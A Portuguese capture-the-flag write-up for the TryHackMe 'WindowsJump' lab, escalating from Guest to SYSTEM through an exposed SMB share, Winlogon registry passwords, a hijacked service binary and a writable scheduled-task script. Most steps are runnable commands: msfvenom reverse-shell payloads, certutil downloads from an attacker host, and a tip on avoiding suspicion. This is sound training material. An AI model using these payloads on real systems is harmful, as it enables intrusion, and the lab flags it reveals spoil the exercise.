# 🪟 TryHackMe — WindowsJump Writeup

> **Dificuldade:** Iniciante/Intermediário  
> **Objetivo:** Escalar privilégios em uma máquina Windows partindo do usuário Guest até NT AUTHORITY\SYSTEM  
> **Trilha:** `guest → thmuser → notadmin → svcadmin → SYSTEM`

---

## 📋 Índice

1. [Reconhecimento](#reconhecimento)
2. [Acesso Inicial — Guest](#acesso-inicial--guest)
3. [Escalação 1 — Guest → thmuser](#escalação-1--guest--thmuser)
4. [Escalação 2 — thmuser → notadmin](#escalação-2--thmuser--notadmin)
5. [Escalação 3 — notadmin → svcadmin](#escalação-3--notadmin--svcadmin)
6. [Escalação 4 — svcadmin → SYSTEM](#escalação-4--svcadmin--system)
7. [Flags](#flags)
8. [Conceitos Aprendidos](#conceitos-aprendidos)
9. [Ferramentas Utilizadas](#ferramentas-utilizadas)

---

## 🔍 Reconhecimento

### Scan de portas com Nmap

```bash
nmap -p- -T4 <IP_ALVO>
```

**Portas encontradas:**

| Porta | Serviço | Relevância |
|-------|---------|-----------|
| 135 | MSRPC | RPC do Windows |
| 139 | NetBIOS-SSN | Comunicação de rede legada |
| 445 | Microsoft-DS | SMB |
| 3389 | MS-WBT-Server | RDP — Acesso remoto gráfico |
| 5985 | WinRM (HTTP) | Execução remota de comandos |
| 47001 | WinRM | Execução remota de comandos |

**Informações adicionais coletadas via CrackMapExec:**
- Nome da máquina: `PRIVESC`
- Domínio: `privesc`
- Sistema: `Windows 10.0 Build 17763`

---

## 🚪 Acesso Inicial — Guest

### Enumeração de SMB

Com o scan completo, identificamos o SMB (porta 445) ativo. Listamos os shares disponíveis sem autenticação:

```bash
smbclient -L //<IP_ALVO> -N
```

**Shares encontrados:**

| Share | Tipo | Descrição |
|-------|------|-----------|
| ADMIN$ | Disk | Remote Admin |
| C$ | Disk | Default share |
| IPC$ | IPC | Remote IPC |
| **Public** | Disk | **Public file share** ⭐ |

### Acesso ao share Public

```bash
smbclient //<IP_ALVO>/Public -U guest%
```

```
smb: \> ls
  welcome.txt    A    177
```

### Leitura do welcome.txt

```bash
smb: \> get welcome.txt
```

```
Welcome to CORP-NET.

New employee default credentials
================================
Username : thmuser
Password : Password1!

Please change your password after first login.
```

> 💡 **Credenciais do thmuser encontradas no compartilhamento público!**

---

## 🔑 Escalação 1 — Guest → thmuser

### Conexão via RDP

```bash
xfreerdp /u:thmuser /p:"Password1!" /v:<IP_ALVO> /cert:ignore
```

### Flag 1

Após logar como thmuser, a flag estava no Desktop mas oculta. Usamos PowerShell para encontrá-la:

```powershell
Get-ChildItem C:\ -Recurse -Filter "flag1.txt" -ErrorAction SilentlyContinue
```

**Localização:** `C:\Users\thmuser\Desktop\flag1.txt`

```
THM{5mb_cr3d5_1n_th3_5h4r3}
```

---

## 🔑 Escalação 2 — thmuser → notadmin

### Enumeração de credenciais no Registro

Verificamos o Winlogon no registro, que frequentemente armazena senhas de autologon em texto claro:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

**Resultado:**
```
DefaultUserName    REG_SZ    notadmin
DefaultPassword    REG_SZ    P@ssw0rd!
```

> 💡 **Credenciais do notadmin encontradas no Winlogon Registry!**

### Conexão via RDP como notadmin

```bash
xfreerdp /u:notadmin /p:"P@ssw0rd!" /v:<IP_ALVO> /cert:ignore
```

### Flag 2

**Localização:** `C:\Users\notadmin\Desktop\flag2.txt`

---

## 🔑 Escalação 3 — notadmin → svcadmin

### Descoberta do serviço THMSvc

Buscamos por referências ao svcadmin no registro:

```cmd
reg query HKLM /f svcadmin /t REG_SZ /s 2>nul
```

**Resultado:**
```
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\THMSvc
    ObjectName    REG_SZ    .\svcadmin
```

Detalhes do serviço:

```cmd
reg query "HKLM\SYSTEM\CurrentControlSet\Services\THMSvc"
```

```
ImagePath   → C:\Windows\THMSVC\svc.exe
ObjectName  → .\svcadmin
Description → TryHackMe background maintenance service
```

### Substituição do binário do serviço

O notadmin tem permissão de escrita na pasta `C:\Windows\THMSVC\`. Criamos um payload malicioso:

**Na AttackBox:**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP_ATTACKBOX> LPORT=4444 -f exe-service -o svc.exe
python3 -m http.server 8080
nc -lvnp 4444
```

**No CMD como notadmin:**
```cmd
certutil -urlcache -split -f http://<IP_ATTACKBOX>:8080/svc.exe C:\Users\Public\svc.exe & copy /Y C:\Users\Public\svc.exe C:\Windows\THMSVC\svc.exe & sc stop THMSvc & sc start THMSvc
```

> 💡 **Shell reversa recebida como svcadmin!**

### Flag 3

**Localização:** `C:\Users\svcadmin\Desktop\flag3.txt`

---

## 🔑 Escalação 4 — svcadmin → SYSTEM

### Descoberta da tarefa agendada

Identificamos que existia um arquivo `cleanup.bat` em `C:\Windows\Tasks\` com permissões de escrita e executado como SYSTEM.

### Exploração via Task Write

**Na AttackBox:**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP_ATTACKBOX> LPORT=5555 -f exe -o shell.exe
python3 -m http.server 8000
rlwrap nc -lvnp 5555
```

**No shell do svcadmin:**
```cmd
certutil -urlcache -split -f http://<IP_ATTACKBOX>:8000/shell.exe C:\Windows\Tasks\shell.exe
cmd /c "echo C:\Windows\Tasks\shell.exe > C:\Windows\Tasks\cleanup.bat"
```

Quando a tarefa agendada executou o `cleanup.bat`, o `shell.exe` foi executado como **SYSTEM**.

> 💡 **Shell recebida como NT AUTHORITY\SYSTEM!**

### Verificação

```cmd
whoami
```
```
nt authority\system
```

### Flag 4

**Localização:** `C:\flag4.txt`

```
THM{t4sk_wr1t3_t0_SYST3M}
```

---

## 🏆 Flags

| Flag | Localização | Conteúdo |
|------|-------------|---------|
| flag1.txt | `C:\Users\thmuser\Desktop\` | `THM{5mb_cr3d5_1n_th3_5h4r3}` |
| flag2.txt | `C:\Users\notadmin\Desktop\` | — |
| flag3.txt | `C:\Users\svcadmin\Desktop\` | — |
| flag4.txt | `C:\` | `THM{t4sk_wr1t3_t0_SYST3M}` |

---

## 🧠 Conceitos Aprendidos

### 1. SMB — Server Message Block
Protocolo de compartilhamento de arquivos do Windows. Shares públicos mal configurados podem expor credenciais.

### 2. RDP — Remote Desktop Protocol
Protocolo de acesso remoto gráfico (porta 3389). Permite login completo na máquina como se estivesse fisicamente presente.

### 3. WinRM — Windows Remote Management
Alternativa ao RDP para execução remota de comandos via linha de comando (portas 5985/5986). Ferramenta: `evil-winrm`.

### 4. Winlogon Autologon
Chave do registro que armazena credenciais para login automático em texto claro:
```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
```

### 5. Binary Hijacking de Serviço
Quando um serviço roda com permissões elevadas e o executável pode ser substituído por um usuário menos privilegiado, é possível executar código com as permissões do serviço.

### 6. Task Scheduler Write
Tarefas agendadas que executam como SYSTEM podem ser exploradas se o atacante tiver permissão de escrita nos arquivos de script executados pela tarefa.

### 7. msfvenom
Ferramenta do Metasploit para geração de payloads maliciosos:
```bash
# Reverse shell para substituir serviço Windows
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORTA> -f exe-service -o payload.exe

# Reverse shell executável comum
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORTA> -f exe -o shell.exe
```

### 8. certutil
Ferramenta nativa do Windows usada como downloader de arquivos:
```cmd
certutil -urlcache -split -f http://<IP>:<PORTA>/arquivo.exe C:\destino\arquivo.exe
```

---

## 🛠️ Ferramentas Utilizadas

| Ferramenta | Uso |
|-----------|-----|
| `nmap` | Reconhecimento de portas e serviços |
| `smbclient` | Acesso a compartilhamentos SMB |
| `crackmapexec` | Enumeração SMB/WinRM |
| `xfreerdp` | Acesso remoto via RDP |
| `evil-winrm` | Shell remota via WinRM |
| `msfvenom` | Geração de payloads maliciosos |
| `netcat (nc)` | Listener para reverse shells |
| `rlwrap` | Melhora a interatividade da shell |
| `python3 -m http.server` | Servidor HTTP para transferência de arquivos |
| `certutil` | Download de arquivos no Windows |

---

## 📌 Dicas Gerais

- Sempre faça um scan completo de portas com `nmap -p-` antes de começar
- Shares SMB públicos são fontes comuns de credenciais em ambientes mal configurados
- O registro do Windows (`reg query`) é uma fonte rica de informações sobre a configuração do sistema
- Serviços rodando com usuários específicos são vetores clássicos de escalação de privilégios
- Tarefas agendadas com permissões de escrita são altamente exploráveis
- Use `whoami /priv` e `whoami /groups` para entender os privilégios do usuário atual
- O `certutil` é um downloader nativo do Windows — muito útil para transferir arquivos sem levantar suspeita

---

*Writeup produzido durante a resolução da room WindowsJump no TryHackMe.*
